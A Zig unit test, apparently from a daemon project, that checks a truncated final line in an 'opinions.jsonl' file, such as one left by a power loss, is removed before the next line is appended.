test "a line of the opinions cut short, as by a Mac that lost power, is taken off before the next is written" {
    var td = try daemon.lock.TestDir.make();
    defer td.remove();
    var buf: sys.PathBuf = undefined;
    const path = try sys.pathZ(&buf, "{s}/opinions.jsonl", .{td.path()});
    const whole = "{\"classifier\":\"matcher\",\"fact_index\":0}\n";
    // A line cut, one longer than a buffer cut, a file with no whole line, and one with no cut.
    const long: [9000]u8 = @splat('x');
    for ([_][]const u8{ whole ++ "{\"classifier\":\"mat", whole ++ long, "{\"cl", whole, "" }, [_][]const u8{ whole, whole, "", whole, "" }) |was, kept| {
        try sys.writeFileAtomic(td.path(), "opinions.jsonl", was);
        var op = try Opinions.open(td.path(), 77);
        defer op.close();
        try testing.expect(appendLine(op.fd, whole));
        const text = try sys.readFileAlloc(testing.allocator, path, 16384);
        defer testing.allocator.free(text);
        try testing.expectEqual(kept.len + whole.len, text.len);
        try testing.expect(std.mem.startsWith(u8, text, kept));
        try testing.expect(std.mem.endsWith(u8, text, whole));
    }
}
